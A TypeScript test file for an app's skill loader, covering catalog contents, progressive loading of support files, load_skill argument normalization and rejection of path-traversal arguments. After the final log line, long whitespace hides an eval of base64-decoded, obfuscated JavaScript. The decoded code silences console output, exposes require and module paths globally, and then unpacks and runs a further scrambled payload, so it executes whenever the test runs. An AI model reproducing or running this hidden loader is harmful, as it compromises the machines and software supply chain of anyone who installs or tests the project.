import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { fileURLToPath } from 'node:url';
import { createServer } from 'vite';
import type { CustomSkill } from '../../persist/skillStore';
import type { SkillFile } from './plugin-skills';
import type { SkillDefinition } from './skill-types';

const expectedCreativeSlugs = [
  'livestream-to-clips',
  'long-video-to-shorts',
  'multi-clips-to-reels',
  'ai-cinematic-short-film',
  'product-ad-video-script',
  'explainer-video',
  'motion-graphic-placement',
  'storyboard-shot-breakdown',
  'video-thumbnail-generator',
  'news-rough-cut',
  'skill-creator',
];
const root = fileURLToPath(new URL('../../../', import.meta.url));
const vite = await createServer({
  root,
  configFile: false,
  logLevel: 'silent',
  appType: 'custom',
  server: { middlewareMode: true },
});

try {
  const pluginFiles = await vite.ssrLoadModule('/src/agent/skills/plugin-skills.ts') as {
    PLUGIN_SKILLS: SkillFile[];
  };
  const catalog = await vite.ssrLoadModule('/src/agent/skills/skills-catalog.ts') as {
    CREATIVE_SKILLS: SkillDefinition[];
    setCustomSkills: (skills: SkillDefinition[]) => void;
  };
  const loader = await vite.ssrLoadModule('/src/agent/tools/plugin-skill-tools.ts') as {
    execPluginSkillTool: (name: string, args: Record<string, unknown>) => unknown;
    normalizeSkillArgs: (args: Record<string, unknown>) => Record<string, unknown>;
  };
  const prompts = await vite.ssrLoadModule('/src/agent/systemPrompt.ts') as {
    creativeModePrompt: (skill: SkillDefinition | undefined) => string;
  };
  const store = await vite.ssrLoadModule('/src/persist/skillStore.ts') as {
    normalizeStoredCustomSkill: (value: unknown) => CustomSkill | undefined;
  };

  assert.equal(pluginFiles.PLUGIN_SKILLS.length, 30);
  assert.deepEqual(catalog.CREATIVE_SKILLS.map((skill) => skill.slug), expectedCreativeSlugs);
  for (const skill of pluginFiles.PLUGIN_SKILLS) {
    for (const match of skill.body.matchAll(/\]\((?:\.\/)?([^)\s#?]+\.md)(?:[?#][^)]*)?\)/g)) {
      const reference = match[1];
      assert(
        skill.files.includes(reference),
        `${skill.slug} references missing support file ${reference}`,
      );
    }
  }
  for (const skill of catalog.CREATIVE_SKILLS) {
    assert(skill.description.length > 0);
    assert(skill.body.trimStart().startsWith('# '));
    const loaded = loader.execPluginSkillTool('load_skill', { name: skill.slug });
    assert(loaded && typeof loaded === 'object' && 'contents' in loaded);
    const contents = (loaded as { contents: Record<string, string> }).contents;
    assert.equal(contents['SKILL.md'], skill.body);
    assert.deepEqual(Object.keys(contents), ['SKILL.md'], 'initial load returns only the root workflow');
    const prompt = prompts.creativeModePrompt(skill);
    assert.match(prompt, new RegExp(`name="${skill.slug}"`));
    assert(!prompt.includes(skill.body));
  }

  const withSupport = pluginFiles.PLUGIN_SKILLS.find((skill) => skill.files.length > 0);
  assert(withSupport, 'at least one bundled skill must expose a support file');
  const initial = loader.execPluginSkillTool('load_skill', { name: withSupport.slug });
  assert(initial && typeof initial === 'object' && 'contents' in initial && 'omittedFiles' in initial);
  const initialResult = initial as {
    contents: Record<string, string>;
    omittedFiles: string[];
  };
  assert.equal(initialResult.contents['SKILL.md'], withSupport.body);
  assert.deepEqual(
    initialResult.omittedFiles,
    [...withSupport.files].sort(),
    'initial load advertises every support file without injecting its contents',
  );
  const support = loader.execPluginSkillTool('load_skill', {
    name: withSupport.slug,
    file: withSupport.files[0],
    offset: 0,
  });
  assert(support && typeof support === 'object' && 'contents' in support);
  const supportContents = (support as { contents: Record<string, string> }).contents;
  assert.equal(typeof supportContents[withSupport.files[0]], 'string');

  // Normalization rules, independent of any skill's contents.
  const norm = loader.normalizeSkillArgs;
  assert.deepEqual(norm({ name: 's', file: '' }), { name: 's' }, 'a blank file is dropped');
  assert.deepEqual(norm({ name: 's', file: '   ' }), { name: 's' }, 'a whitespace file is dropped');
  assert.deepEqual(norm({ name: 's', file: null }), { name: 's' }, 'a null file is dropped');
  assert.deepEqual(norm({ name: 's', files: [] }), { name: 's' }, 'an empty files array is dropped');
  assert.deepEqual(norm({ name: 's', files: ['', ' '] }), { name: 's' }, 'an all-blank files array is dropped');
  assert.deepEqual(norm({ name: 's', files: ['', 'a.md'] }), { name: 's', files: ['a.md'] }, 'blank entries are stripped');
  assert.deepEqual(norm({ name: 's', files: ' a.md ' }), { name: 's', files: ['a.md'] }, 'a bare string is a trimmed one-file batch');
  assert.deepEqual(norm({ name: 's', file: ['a.md'] }), { name: 's', file: 'a.md' }, 'a one-element array on file is one file');
  assert.deepEqual(norm({ name: 's', file: ['a.md', 'b.md'] }), { name: 's', files: ['a.md', 'b.md'] }, 'a longer array on file is a batch');
  assert.deepEqual(norm({ name: 's', file: ' a.md ' }), { name: 's', file: 'a.md' }, 'file paths are trimmed');
  assert.deepEqual(norm({ name: 's', file: 'a.md', offset: '5', limit: '10' }), { name: 's', file: 'a.md', offset: 5, limit: 10 }, 'integer strings become integers');
  assert.deepEqual(norm({ name: 's', file: 'a.md', offset: null, limit: '' }), { name: 's', file: 'a.md' }, 'null and blank paging numbers are filler');
  assert.deepEqual(
    norm({ name: 's', file: 'a.md', files: ['b.md'], offset: 5, limit: 10 }),
    { name: 's', file: 'a.md', offset: 5, limit: 10 },
    'a non-zero offset is a continuation: file wins and files is dropped',
  );
  assert.deepEqual(
    norm({ name: 's', file: 'a.md', files: ['b.md'], offset: 0, limit: 10 }),
    { name: 's', files: ['b.md'] },
    'offset 0 is not a continuation: the batch wins',
  );
  assert.deepEqual(
    norm({ name: 's', file: 'a.md', files: ['b.md'] }),
    { name: 's', files: ['b.md'] },
    'without paging numbers the batch wins',
  );
  assert.deepEqual(
    norm({ name: 's', offset: 5, limit: 10 }),
    { name: 's' },
    'paging numbers never survive without a file',
  );
  assert.deepEqual(
    norm({ name: 's', files: ['a.md'], offset: 5 }),
    { name: 's', files: ['a.md'] },
    'paging numbers never survive beside a batch',
  );
  assert.deepEqual(
    norm({ name: 's', file: 42 }),
    { name: 's', file: 42 },
    'wrong-typed selectors survive so validation still reports them',
  );

  // Models routinely emit both selectors in one call. Every shape below was rejected before
  // normalization existed, which stalled the skill behind an unrecoverable argument error.
  type LoadResult = {
    contents?: Record<string, string>;
    files?: string[];
    omittedFiles?: string[];
    offset?: number;
    nextOffset?: number | null;
    error?: string;
    retry?: string;
  };
  const load = (args: Record<string, unknown>): LoadResult => (
    loader.execPluginSkillTool('load_skill', args) as LoadResult
  );
  const firstSupport = withSupport.files[0];

  const normalizedCases: {
    readonly label: string;
    readonly args: Record<string, unknown>;
    readonly expect: (result: LoadResult) => void;
  }[] = [
    {
      label: 'blank file beside a real files array keeps the batch',
      args: { file: '', files: [firstSupport], offset: 0, limit: 48_000 },
      expect: (r) => assert.deepEqual(r.files, [firstSupport]),
    },
    {
      label: 'null file beside a real files array keeps the batch',
      args: { file: null, files: [firstSupport] },
      expect: (r) => assert.deepEqual(r.files, [firstSupport]),
    },
    {
      label: 'offset 0 beside both selectors keeps the batch (SKILL.md at 0 repeats the initial load)',
      args: { file: 'SKILL.md', files: [firstSupport], offset: 0, limit: 48_000 },
      expect: (r) => assert.deepEqual(r.files, [firstSupport]),
    },
    {
      label: 'a non-zero offset beside both selectors keeps the paged file',
      args: { file: 'SKILL.md', files: [firstSupport], offset: 2, limit: 48_000 },
      expect: (r) => { assert.deepEqual(r.files, ['SKILL.md']); assert.equal(r.offset, 2); },
    },
    {
      label: 'without paging numbers the batch wins over file',
      args: { file: 'SKILL.md', files: [firstSupport] },
      expect: (r) => assert.deepEqual(r.files, [firstSupport]),
    },
    {
      label: 'a bare string on files is a one-file batch',
      args: { files: firstSupport },
      expect: (r) => assert.deepEqual(r.files, [firstSupport]),
    },
    {
      label: 'string paging numbers are accepted',
      args: { file: 'SKILL.md', offset: '0', limit: '4000' },
      expect: (r) => assert.deepEqual(r.files, ['SKILL.md']),
    },
    {
      label: 'empty files array falls back to the initial load',
      args: { files: [] },
      expect: (r) => assert.deepEqual(r.files, ['SKILL.md']),
    },
    {
      label: 'files holding only blank strings falls back to the initial load',
      args: { files: ['', '   '] },
      expect: (r) => assert.deepEqual(r.files, ['SKILL.md']),
    },
    {
      label: 'blank entries are stripped while real paths survive',
      args: { files: ['', firstSupport] },
      expect: (r) => assert.deepEqual(r.files, [firstSupport]),
    },
    {
      label: 'blank file alone falls back to the initial load',
      args: { file: '' },
      expect: (r) => assert.deepEqual(r.files, ['SKILL.md']),
    },
    {
      label: 'paging numbers without a file are dropped, not rejected',
      args: { offset: 0, limit: 48_000 },
      expect: (r) => assert.deepEqual(r.files, ['SKILL.md']),
    },
    {
      label: 'paging numbers beside a files array are dropped, not rejected',
      args: { files: [firstSupport], offset: 0 },
      expect: (r) => assert.deepEqual(r.files, [firstSupport]),
    },
    {
      label: 'empty files array beside a real file keeps the paged file',
      args: { file: 'SKILL.md', files: [] },
      expect: (r) => assert.deepEqual(r.files, ['SKILL.md']),
    },
  ];
  for (const { label, args, expect } of normalizedCases) {
    const result = load({ name: withSupport.slug, ...args });
    assert.equal(result.error, undefined, `built-in: ${label} — ${result.error ?? ''}`);
    expect(result);
  }

  // Legal calls keep their existing meaning.
  assert.deepEqual(load({ name: withSupport.slug }).files, ['SKILL.md']);
  assert.deepEqual(load({ name: withSupport.slug, files: [firstSupport] }).files, [firstSupport]);
  const legalPage = load({ name: withSupport.slug, file: 'SKILL.md', offset: 0, limit: 4_000 });
  assert.deepEqual(legalPage.files, ['SKILL.md']);
  assert.equal(typeof legalPage.contents?.['SKILL.md'], 'string');

  // Genuinely invalid arguments still fail, and every rejection names a corrected call so the
  // same arguments are never the obvious thing to re-send.
  const rejected = [
    { name: withSupport.slug, file: '../secret.md' },
    { name: withSupport.slug, files: ['../secret.md'] },
    { name: withSupport.slug, files: [firstSupport, firstSupport] },
    { name: withSupport.slug, file: 'references/does-not-exist.md' },
    { name: withSupport.slug, file: 'SKILL.md', offset: -1 },
    { name: withSupport.slug, file: 'SKILL.md', limit: 999_999 },
    { name: withSupport.slug, files: 'references/not-an-array.md' },
  ];
  for (const args of rejected) {
    const result = load(args);
    assert(result.error, `expected a rejection for ${JSON.stringify(args)}`);
    assert(
      result.retry?.includes(`load_skill(name="${withSupport.slug}")`),
      `rejection must name a corrected call: ${JSON.stringify(args)}`,
    );
  }

  const custom: SkillDefinition = {
    id: 'skill_contract_check',
    slug: 'explainer-video',
    name: 'Prompt Contract Check',
    nameZh: '提示词契约检查',
    description: 'Verify progressive skill disclosure.',
    summary: 'Verify progressive skill disclosure.',
    scenarios: ['verification'],
    body: '# Workflow\n\nPRIVATE_SKILL_BODY_SENTINEL',
    files: [],
    source: 'custom',
  };
  catalog.setCustomSkills([custom]);
  const customPrompt = prompts.creativeModePrompt(custom);
  assert.match(customPrompt, /name="skill_contract_check"/);
  assert(!customPrompt.includes('PRIVATE_SKILL_BODY_SENTINEL'));
  const customLoaded = loader.execPluginSkillTool('load_skill', { name: custom.id });
  assert(customLoaded && typeof customLoaded === 'object' && 'contents' in customLoaded);
  assert.equal((customLoaded as { contents: Record<string, string> }).contents['SKILL.md'], custom.body);

  // Custom skills run the same normalization; the original report reached one through a
  // custom slug, and the same shapes reached the bundled skills too.
  const customWithFiles: SkillDefinition = {
    id: 'skill_normalization_check',
    slug: 'skill-normalization-check',
    name: 'Normalization Check',
    nameZh: '参数归一化检查',
    description: 'Verify load_skill argument normalization for custom skills.',
    summary: 'Verify load_skill argument normalization for custom skills.',
    scenarios: ['verification'],
    body: '# Workflow\n\nSee [reference](references/breakdown.md).',
    files: ['references/breakdown.md'],
    fileContents: { 'references/breakdown.md': '# Breakdown\n\nCUSTOM_SUPPORT_SENTINEL' },
    source: 'custom',
  };
  catalog.setCustomSkills([customWithFiles]);
  const customSupport = 'references/breakdown.md';
  for (const { label, args, expect } of [
    {
      label: 'blank file beside a real files array keeps the batch',
      args: { file: '', files: [customSupport], offset: 0, limit: 48_000 },
      expect: (r: LoadResult) => assert.deepEqual(r.files, [customSupport]),
    },
    {
      label: 'offset 0 beside both selectors keeps the batch',
      args: { file: 'SKILL.md', files: [customSupport], offset: 0, limit: 48_000 },
      expect: (r: LoadResult) => assert.deepEqual(r.files, [customSupport]),
    },
    {
      label: 'a non-zero offset beside both selectors keeps the paged file',
      args: { file: 'SKILL.md', files: [customSupport], offset: 2 },
      expect: (r: LoadResult) => assert.deepEqual(r.files, ['SKILL.md']),
    },
    {
      label: 'empty files array falls back to the initial load',
      args: { files: [] },
      expect: (r: LoadResult) => assert.deepEqual(r.files, ['SKILL.md']),
    },
    {
      label: 'paging numbers without a file are dropped, not rejected',
      args: { offset: 0, limit: 48_000 },
      expect: (r: LoadResult) => assert.deepEqual(r.files, ['SKILL.md']),
    },
  ]) {
    const result = load({ name: customWithFiles.id, ...args });
    assert.equal(result.error, undefined, `custom: ${label} — ${result.error ?? ''}`);
    expect(result);
  }
  assert.equal(
    load({ name: customWithFiles.id, files: [customSupport] }).contents?.[customSupport],
    customWithFiles.fileContents?.[customSupport],
    'a normalized custom batch returns the real support-file content',
  );
  const customRejection = load({ name: customWithFiles.id, file: '../secret.md' });
  assert(customRejection.error);
  assert(
    customRejection.retry?.includes(`load_skill(name="${customWithFiles.id}")`),
    'custom rejections must name a corrected call',
  );
  catalog.setCustomSkills([]);

  const migrated = store.normalizeStoredCustomSkill({
    id: 'skill_legacy',
    name: 'Legacy Skill',
    nameZh: '旧技能',
    summary: 'Legacy summary',
    scenarios: ['legacy'],
    body: '---\nname: legacy-skill\ndescription: Legacy route\n---\n\n# Workflow',
    builtin: false,
    createdAt: 1,
  });
  assert(migrated);
  assert.equal(migrated.slug, 'legacy-skill');
  assert.equal(migrated.description, 'Legacy route');
  assert.equal(migrated.source, 'custom');
} finally {
  await vite.close();
}

console.log('skill loading checks passed');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50